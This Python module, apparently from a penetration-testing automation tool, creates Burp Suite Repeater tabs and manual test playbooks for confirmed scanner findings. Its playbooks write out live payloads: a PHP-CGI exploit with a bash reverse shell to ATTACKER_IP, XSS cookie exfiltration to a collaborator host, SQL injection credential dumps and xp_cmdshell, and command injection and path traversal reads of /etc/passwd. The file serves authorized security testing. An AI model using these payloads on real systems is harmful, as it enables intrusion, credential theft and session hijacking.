"""
core/repeater_playbook.py

Burp Suite Repeater Tab Seeding & Manual Testing Playbook Generator.
Automatically seeds named Repeater tabs via Burp MCP for confirmed High & Critical findings,
with authentic HTTP wire requests (preserving active session cookies) and context-aware,
parameter-specific escalation payloads tailored to the detected tech stack.
"""

import json
import logging
import re
import urllib.parse
from typing import Any, Dict, List, Optional

logger = logging.getLogger("ai_asset_discovery.core.repeater_playbook")


class RepeaterPlaybookEngine:
    """
    Automated Burp Repeater integration & manual verification playbook generator.
    Produces high-fidelity, actionable Repeater tabs with valid requests and real payloads.
    """

    @classmethod
    def _extract_param_name(cls, url_str: str, finding: Dict[str, Any]) -> str:
        """Extracts the specific vulnerable parameter name from URL or finding metadata."""
        for k in ("parameter", "param", "vuln_param", "field", "fuzz_param"):
            if finding.get(k):
                return str(finding[k])
        # Parse from URL query string
        parsed = urllib.parse.urlparse(url_str)
        if parsed.query:
            q_pairs = urllib.parse.parse_qsl(parsed.query)
            if q_pairs:
                for k, v in q_pairs:
                    if any(p in k.lower() for p in ("id", "user", "search", "query", "cat", "item", "page", "file", "url", "cmd", "exec", "name")):
                        return k
                return q_pairs[0][0]
        return "param"

    @classmethod
    def _detect_dbms(cls, tech_stack: List[str], text_corpus: str) -> str:
        """Determines backend DBMS from tech stack and response corpus."""
        combined = " ".join(tech_stack).lower() + " " + text_corpus.lower()
        if any(k in combined for k in ("mysql", "mariadb")):
            return "mysql"
        if any(k in combined for k in ("postgres", "postgresql", "pgsql")):
            return "postgresql"
        if any(k in combined for k in ("mssql", "sql server", "microsoft")):
            return "mssql"
        if any(k in combined for k in ("oracle", "ora-")):
            return "oracle"
        if any(k in combined for k in ("sqlite", "sqlite3")):
            return "sqlite"
        return "mysql"  # default standard for web testbeds

    @classmethod
    def _detect_os(cls, tech_stack: List[str], text_corpus: str) -> str:
        """Determines target operating system from tech stack and response corpus."""
        combined = " ".join(tech_stack).lower() + " " + text_corpus.lower()
        if any(k in combined for k in ("windows", "iis", "win32", "win64", "c:\\")):
            return "windows"
        return "linux"

    @classmethod
    def generate_playbook(
        cls,
        finding: Dict[str, Any],
        tab_name: str,
        technologies: Optional[List[str]] = None,
    ) -> Dict[str, Any]:
        """Creates structured human testing recipe with reproduction steps and escalation payloads."""
        tech_list = technologies or []
        finding_text = f"{finding.get('name', '')} {finding.get('template_id', '')} {finding.get('description', '')} {str(finding.get('raw', {}))}"
        target_url = finding.get("matched_at") or finding.get("url") or ""
        param = cls._extract_param_name(target_url, finding)
        dbms = cls._detect_dbms(tech_list, finding_text)
        os_env = cls._detect_os(tech_list, finding_text)
        cve_id = next((c for c in finding.get("cve_ids", []) if "cve-" in c.lower()), "")

        cat = cls._categorize_finding(finding)

        # 1. Specialized CVE Playbooks
        if "cve-2012-1823" in cve_id.lower() or "cve-2012-1823" in finding.get("template_id", "").lower():
            return {
                "tab_name": tab_name,
                "category": "cve_exploit",
                "vulnerability": "PHP-CGI Remote Code Execution (CVE-2012-1823)",
                "target_url": target_url,
                "steps": [
                    "1. In Burp Repeater, ensure the request is POST.",
                    "2. Append query string: ?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input",
                    "3. Put PHP code in request body: <?php system('id; uname -a'); ?>",
                    "4. Click 'Send' and observe command execution output in response.",
                ],
                "escalation_payloads": [
                    "System Info: <?php system('id; uname -a'); ?>",
                    "Read /etc/passwd: <?php system('cat /etc/passwd'); ?>",
                    "List webroot: <?php system('ls -la'); ?>",
                    "Reverse shell: <?php system('bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'); ?>",
                ],
                "remediation": "Update PHP to 5.3.12/5.4.2 or disable CGI wrapper mode in web server config.",
            }

        # 2. SQL Injection
        if cat == "sqli":
            if dbms == "mysql":
                escalation = [
                    f"Fingerprint Version: {param}=' UNION SELECT 1, @@version #",
                    f"Current User & DB: {param}=' UNION SELECT 1, CONCAT_WS(':', user(), database()) #",
                    f"Enumerate Tables: {param}=' UNION SELECT 1, GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database() #",
                    f"Dump Credentials: {param}=' UNION SELECT 1, GROUP_CONCAT(CONCAT_WS(':', user, password)) FROM users #",
                    f"Error-Based Extraction: {param}=' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT @@version), 0x7e)) #",
                ]
            elif dbms == "postgresql":
                escalation = [
                    f"Fingerprint Version: {param}=' UNION SELECT null, version()--",
                    f"Current User: {param}=' UNION SELECT null, current_user--",
                    f"Enumerate Tables: {param}=' UNION SELECT null, table_name FROM information_schema.tables WHERE table_schema='public'--",
                    f"Time-Based Verification: {param}'; SELECT pg_sleep(5)--",
                ]
            elif dbms == "mssql":
                escalation = [
                    f"Fingerprint Version: {param}=' UNION SELECT null, @@version--",
                    f"Current User: {param}=' UNION SELECT null, user_name()--",
                    f"Command Execution: {param}'; EXEC xp_cmdshell 'whoami'--",
                ]
            else:
                escalation = [
                    f"Authentication Bypass: {param}=' OR '1'='1'--",
                    f"Union Extraction: {param}=' UNION SELECT 1, 'vulnerable'--",
                    f"Time Delay: {param}'; WAITFOR DELAY '0:0:5'--",
                ]

            return {
                "tab_name": tab_name,
                "category": "sqli",
                "vulnerability": f"SQL Injection ({dbms.upper()}) on parameter '{param}'",
                "target_url": target_url,
                "steps": [
                    f"1. Open Repeater tab '{tab_name}' in Burp Suite.",
                    f"2. Inspect the '{param}' parameter in the query or body.",
                    "3. Click 'Send' to confirm response reflection or syntax error.",
                    f"4. Replace '{param}' with escalation payloads to extract schema and credentials.",
                ],
                "escalation_payloads": escalation,
                "remediation": "Use parameterized queries / prepared statements (e.g. PDO, PreparedStatement). Avoid string concatenation.",
            }

        # 3. Cross-Site Scripting (XSS)
        if cat == "xss":
            escalation = [
                f"Standard Alert: {param}=<script>alert(document.domain)</script>",
                f"Image Polyglot: {param}=\"><img src=x onerror=alert(1)>",
                f"SVG Vector: {param}=\"><svg/onload=alert(document.cookie)>",
                f"Session Cookie Exfiltration: {param}=<script>fetch('http://COLLABORATOR/?c='+encodeURIComponent(document.cookie))</script>",
                f"DOM Redirection: {param}=\" onfocus=\"window.location='http://attacker.com'\" autofocus=\"",
            ]
            return {
                "tab_name": tab_name,
                "category": "xss",
                "vulnerability": f"Reflected Cross-Site Scripting on parameter '{param}'",
                "target_url": target_url,
                "steps": [
                    f"1. Open Repeater tab '{tab_name}' in Burp Suite.",
                    f"2. Verify the '{param}' parameter in the request line.",
                    "3. Click 'Send' and switch to the 'Render' tab or search the raw response body.",
                    "4. Confirm that HTML special characters (<, >, \", ') are reflected without entity encoding.",
                ],
                "escalation_payloads": escalation,
                "remediation": "Apply contextual output encoding (e.g. OWASP Java Encoder, htmlspecialchars with ENT_QUOTES) and enforce CSP.",
            }

        # 4. Command Injection (RCE)
        if cat == "rce":
            if os_env == "windows":
                escalation = [
                    f"Whoami: {param}=& whoami",
                    f"Network Config: {param}=| ipconfig /all",
                    f"Directory Listing: {param}=& dir C:\\",
                    f"File Read: {param}=& type C:\\Windows\\win.ini",
                ]
            else:
                escalation = [
                    f"ID & Privileges: {param}=; id",
                    f"System Banner: {param}=| uname -a",
                    f"Read Passwd: {param}=; cat /etc/passwd",
                    f"Environment Variables: {param}=; env",
                    f"Out-of-Band Curl: {param}=; curl http://BURP_COLLABORATOR/",
                ]
            return {
                "tab_name": tab_name,
                "category": "rce",
                "vulnerability": f"OS Command Injection ({os_env.upper()}) on parameter '{param}'",
                "target_url": target_url,
                "steps": [
                    f"1. Open Repeater tab '{tab_name}' in Burp Suite.",
                    f"2. Locate the command parameter '{param}'.",
                    "3. Click 'Send' and inspect response body for operating system command output.",
                    "4. Swap payload with escalation commands to verify execution privileges.",
                ],
                "escalation_payloads": escalation,
                "remediation": "Avoid invoking shell interpreters (exec, system, popen); use strictly typed process execution APIs with individual arguments.",
            }

        # 5. Local File Inclusion / Path Traversal (LFI)
        if cat == "lfi":
            escalation = [
                f"Linux /etc/passwd: {param}=../../../../../../../../etc/passwd",
                f"PHP Base64 Filter: {param}=php://filter/convert.base64-encode/resource=index.php",
                f"PHP Config Inclusion: {param}=php://filter/convert.base64-encode/resource=config/config.inc.php",
                f"Windows win.ini: {param}=..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
                f"Null Byte (PHP < 5.3.4): {param}=../../../../../../etc/passwd%00",
            ]
            return {
                "tab_name": tab_name,
                "category": "lfi",
                "vulnerability": f"Local File Inclusion / Path Traversal on parameter '{param}'",
                "target_url": target_url,
                "steps": [
                    f"1. Open Repeater tab '{tab_name}' in Burp Suite.",
                    f"2. Observe the file inclusion parameter '{param}'.",
                    "3. Click 'Send' and check if target file contents (e.g. root:x:0:0) appear in response.",
                    "4. Use PHP filter payloads to extract application source code in base64 format.",
                ],
                "escalation_payloads": escalation,
                "remediation": "Use an allowlist of valid file identifiers; avoid passing user input directly into filesystem access routines.",
            }

        # 6. Generic / Fallback
        return {
            "tab_name": tab_name,
            "category": cat,
            "vulnerability": finding.get("name", "Vulnerability"),
            "target_url": target_url,
            "steps": [
                f"1. Open Repeater tab '{tab_name}' in Burp Suite.",
                "2. Review the pre-populated request headers and parameters.",
                "3. Click 'Send' to verify the baseline response.",
                "4. Mutate inputs according to escalation vectors.",
            ],
            "escalation_payloads": [
                f"Parameter fuzzing: probe boundary values on '{param}'",
                "Method tampering: test GET vs POST vs PUT",
                "Header tampering: test X-Forwarded-For, Host, and Referer headers",
            ],
            "remediation": finding.get("remediation", "Implement robust input validation and defensive authorization checks."),
        }

    @classmethod
    def _categorize_finding(cls, finding: Dict[str, Any]) -> str:
        """Determines the core vulnerability category for playbook generation."""
        text = f"{finding.get('name', '')} {finding.get('template_id', '')} {finding.get('type', '')}".lower()
        if "sql" in text:
            return "sqli"
        if "xss" in text or "cross-site" in text:
            return "xss"
        if "lfi" in text or "traversal" in text or "inclusion" in text:
            return "lfi"
        if "rce" in text or "command" in text or "exec" in text or "cgi" in text:
            return "rce"
        if "bola" in text or "idor" in text or "authorization" in text:
            return "bola"
        if "ssrf" in text or "oast" in text:
            return "ssrf"
        return "generic"

    @classmethod
    def _build_authentic_request(
        cls,
        finding: Dict[str, Any],
        matched_at: str,
        auth_headers: Optional[Dict[str, str]] = None,
    ) -> str:
        """
        Constructs an authentic, executable RFC 2616 HTTP request wire format.
        Preserves session cookies and injects the trigger payload so clicking 'Send' in Burp reproduces the flaw.
        """
        try:
            from services.burp_mcp_client import burp_mcp_client
        except Exception:
            burp_mcp_client = None

        active_hdrs = dict(auth_headers or {})

        # If Nuclei/tool provided raw request text, inject auth headers if missing
        raw_candidate = finding.get("request") or finding.get("raw_request")
        if raw_candidate and isinstance(raw_candidate, str) and raw_candidate.startswith(("GET ", "POST ", "PUT ", "DELETE ", "PATCH ", "HEAD ", "OPTIONS ")):
            if "Cookie" in active_hdrs and "Cookie:" not in raw_candidate and "cookie:" not in raw_candidate:
                # Inject Cookie header right after Host:
                host_match = re.search(r"(Host:[^\r\n]+[\r\n]+)", raw_candidate, re.IGNORECASE)
                if host_match:
                    raw_candidate = raw_candidate.replace(
                        host_match.group(1),
                        f"{host_match.group(1)}Cookie: {active_hdrs['Cookie']}\r\n"
                    )
            return raw_candidate

        # Otherwise construct from URL, method, and active session
        method = (finding.get("method") or "GET").upper()
        parsed = urllib.parse.urlparse(matched_at)
        host = parsed.hostname or "127.0.0.1"
        if parsed.port and parsed.port not in (80, 443):
            host = f"{host}:{parsed.port}"

        path = parsed.path or "/"
        if parsed.query:
            path += f"?{parsed.query}"

        hdrs = {
            "Host": host,
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "close",
        }

        # Merge active authenticated session cookies and headers
        for k, v in active_hdrs.items():
            hdrs[k] = v

        body = finding.get("body") or ""
        body_bytes = body.encode("utf-8") if body else b""
        if body or method in ("POST", "PUT", "PATCH"):
            if "Content-Type" not in hdrs and "content-type" not in hdrs:
                hdrs["Content-Type"] = "application/x-www-form-urlencoded"
            hdrs["Content-Length"] = str(len(body_bytes))

        lines = [f"{method} {path} HTTP/1.1"]
        for k, v in hdrs.items():
            lines.append(f"{k}: {v}")
        raw_req = "\r\n".join(lines) + "\r\n\r\n"
        if body:
            raw_req += body

        return raw_req

    @classmethod
    def seed_repeater_tabs(
        cls,
        findings: List[Dict[str, Any]],
        auth_headers: Optional[Dict[str, str]] = None,
        technologies: Optional[List[str]] = None,
        max_tabs: int = 15,
    ) -> List[Dict[str, Any]]:
        """
        Processes high & critical findings, seeds named Repeater tabs via Burp MCP
        pre-populated with authentic HTTP requests, session cookies, and contextual playbooks.
        """
        try:
            from services.burp_mcp_client import burp_mcp_client
        except Exception:
            return findings

        seeded_count = 0
        seen_urls = set()

        for f in findings:
            sev = str(f.get("severity", "")).upper()
            if sev not in ("CRITICAL", "HIGH"):
                continue

            matched_at = f.get("matched_at") or f.get("url") or ""
            if not matched_at or matched_at in seen_urls:
                continue
            seen_urls.add(matched_at)

            if seeded_count >= max_tabs:
                break

            # 1. Clean Tab Name
            parsed = urllib.parse.urlparse(matched_at)
            path_tag = parsed.path.rstrip("/").split("/")[-1] or "/"
            f_name = f.get("name", "Vuln").split(":")[0].strip()
            tab_name = f"[{sev[:4]}] {f_name[:15]} - {path_tag}"[:45]

            # 2. Build Authentic HTTP Request with Active Session State
            raw_req = cls._build_authentic_request(f, matched_at, auth_headers=auth_headers)

            # 3. Seed Repeater tab via Burp MCP
            tab_created = burp_mcp_client.create_repeater_tab(
                tab_name=tab_name,
                target_url=matched_at,
                raw_http_request=raw_req,
            )

            # 4. Generate Context-Aware Manual Verification Playbook
            playbook = cls.generate_playbook(f, tab_name, technologies=technologies)
            f["burp_repeater_tab"] = tab_name if tab_created else None
            f["manual_playbook"] = playbook

            if tab_created:
                seeded_count += 1
                logger.info(f"[Repeater Playbook] Seeded Burp tab '{tab_name}' for {matched_at}")

        return findings
